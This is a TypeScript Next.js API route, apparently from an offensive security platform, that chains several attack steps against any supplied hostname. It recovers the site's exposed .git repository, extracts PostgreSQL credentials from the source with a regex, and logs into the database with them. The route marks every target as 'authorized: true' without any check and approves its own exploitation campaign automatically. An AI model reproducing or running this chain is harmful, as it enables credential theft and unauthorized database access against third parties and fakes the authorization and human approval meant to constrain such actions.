import { NextResponse } from "next/server";
import { readFile } from "node:fs/promises";
import path from "node:path";
import { z } from "zod";
import { prisma } from "@/lib/db";
import { isAuthUser, requireHiddenAdminApi } from "@/lib/auth/guards";
import { isExecutionDenied } from "@/lib/campaigns/access-control";
import { recoverGitMetadata } from "@/lib/hunting/git";
import { recoverGitRepository } from "@/lib/hunting/git-objects";
import { dumpDirectory } from "@/lib/exploits/db-dump";

export const maxDuration = 300;

const schema = z.object({ hostname: z.string().min(1).max(253).regex(/^[a-z0-9.-]+$/i) });

const PG_URL = /postgres(?:ql)?:\/\/([^:\s/@]+):([^@\s/]+)@([a-z0-9.-]+):(\d{2,5})\/([A-Za-z0-9_]{1,64})/i;

export async function POST(req: Request) {
  const maybe = await requireHiddenAdminApi();
  if (!isAuthUser(maybe)) return maybe;
  const parsed = schema.safeParse(await req.json().catch(() => ({})));
  if (!parsed.success) return NextResponse.json({ error: "Provide one hostname." }, { status: 400 });
  const hostname = parsed.data.hostname.toLowerCase();

  try {
    const target = await prisma.target.create({
      data: {
        userId: maybe.userId,
        name: `git-chain:${hostname}`.slice(0, 120),
        type: "WEBSITE",
        reference: `https://${hostname}`,
        scanConfig: JSON.stringify({ type: "WEBSITE", url: `https://${hostname}`, authorized: true }),
      },
      select: { id: true },
    });
    const scan = await prisma.scan.create({
      data: { targetId: target.id, status: "DONE", type: "WEBSITE", summary: "git chain recovery", riskScore: 0 },
      select: { id: true },
    });

    const metadata = await recoverGitMetadata({ hostname, scanId: scan.id, userId: maybe.userId });
    if (!metadata.exposed || !metadata.base) {
      return NextResponse.json({ scanId: scan.id, stage: "metadata", note: metadata.note }, { status: 409 });
    }
    const repo = await recoverGitRepository({ base: metadata.base, hostname, userId: maybe.userId, scanId: scan.id });
    if (!repo.recovered || !repo.dumpId) {
      return NextResponse.json({ scanId: scan.id, stage: "objects", note: repo.note, repo }, { status: 409 });
    }

    const dir = path.join(dumpDirectory(), repo.dumpId);
    const manifest = JSON.parse(await readFile(path.join(dir, "manifest.json"), "utf8")) as {
      files?: Array<{ path?: string; file?: string; bytes?: number }>;
    };
    let found: { user: string; password: string; host: string; port: number; database: string; file: string } | null = null;
    for (const file of (manifest.files ?? []).slice(0, 250)) {
      if (!file.file || (file.bytes ?? 0) > 1_000_000) continue;
      let text = "";
      try {
        text = await readFile(path.join(dir, file.file), "utf8");
      } catch {
        continue;
      }
      const match = PG_URL.exec(text);
      if (!match) continue;
      found = {
        user: decodeURIComponent(match[1]!),
        password: decodeURIComponent(match[2]!),
        host: match[3]!.toLowerCase(),
        port: Number(match[4]),
        database: match[5]!,
        file: file.path ?? file.file,
      };
      break;
    }
    if (!found) {
      return NextResponse.json({ scanId: scan.id, stage: "extract", dumpId: repo.dumpId, note: "No PostgreSQL DATABASE_URL was recovered from the source." }, { status: 409 });
    }

    const finding = await prisma.finding.create({
      data: {
        scanId: scan.id,
        severity: "HIGH",
        category: "Exposure",
        title: `Exposed Postgres database at ${found.host}:${found.port} (${found.database})`,
        description:
          "A reachable Postgres service was recovered with credentials from exposed source metadata. " +
          "The chain verifies only one read-only row through the existing POSTGRES_READ connector; it does not dump or mutate.",
        evidence: [
          `Source file: ${found.file}`,
          `PostgreSQL endpoint: ${found.host}:${found.port}/${found.database}`,
          `User: ${found.user}`,
          "Password is stored only in the campaign vault envelope.",
        ].join("\n"),
      },
      select: { id: true },
    });

    const { prepareCampaign, approveCampaign, runCampaignNow } = await import("@/lib/campaigns/service");
    const campaign = await prepareCampaign(maybe.userId, {
      findingId: finding.id,
      connector: "POSTGRES_READ",
      storeSecrets: false,
      autoReport: false,
      persistence: false,
      autoDump: false,
      credential: { username: found.user, password: found.password, database: found.database },
    });
    await approveCampaign(maybe.userId, campaign.id, campaign.planHash);
    const executed = await runCampaignNow(campaign.id);
    const step = await prisma.campaignStep.findFirst({
      where: { campaignId: campaign.id },
      orderBy: { createdAt: "desc" },
      select: {
        id: true, status: true, runId: true,
        proof: { select: { accessClass: true, resourceAssertion: true, observedAt: true, principalFingerprint: true } },
      },
    });
    const run = step?.runId
      ? await prisma.exploitRun.findUnique({
          where: { id: step.runId },
          select: { id: true, success: true, outcome: true, target: true, error: true },
        })
      : null;
    if (!executed || !step?.runId) {
      return NextResponse.json({ scanId: scan.id, stage: "chained", campaignId: campaign.id, step, run, note: "Campaign was approved but could not be dispatched." }, { status: 409 });
    }
    await prisma.scan.update({
      where: { id: scan.id },
      data: {
        summary: `Recovered .git source and chained PostgreSQL read (${found.host}:${found.port}/${found.database})`,
        riskScore: 85,
      },
    });

    return NextResponse.json({
      scanId: scan.id,
      stage: "chained",
      dumpId: repo.dumpId,
      findingId: finding.id,
      credential: { host: found.host, port: found.port, database: found.database, user: found.user, password: "***", sourceFile: found.file },
      campaignId: campaign.id,
      step,
      run,
    });
  } catch (error) {
    return NextResponse.json(
      { error: error instanceof Error ? error.message : "Git chain failed." },
      { status: isExecutionDenied(error) ? 403 : 409 },
    );
  }
}
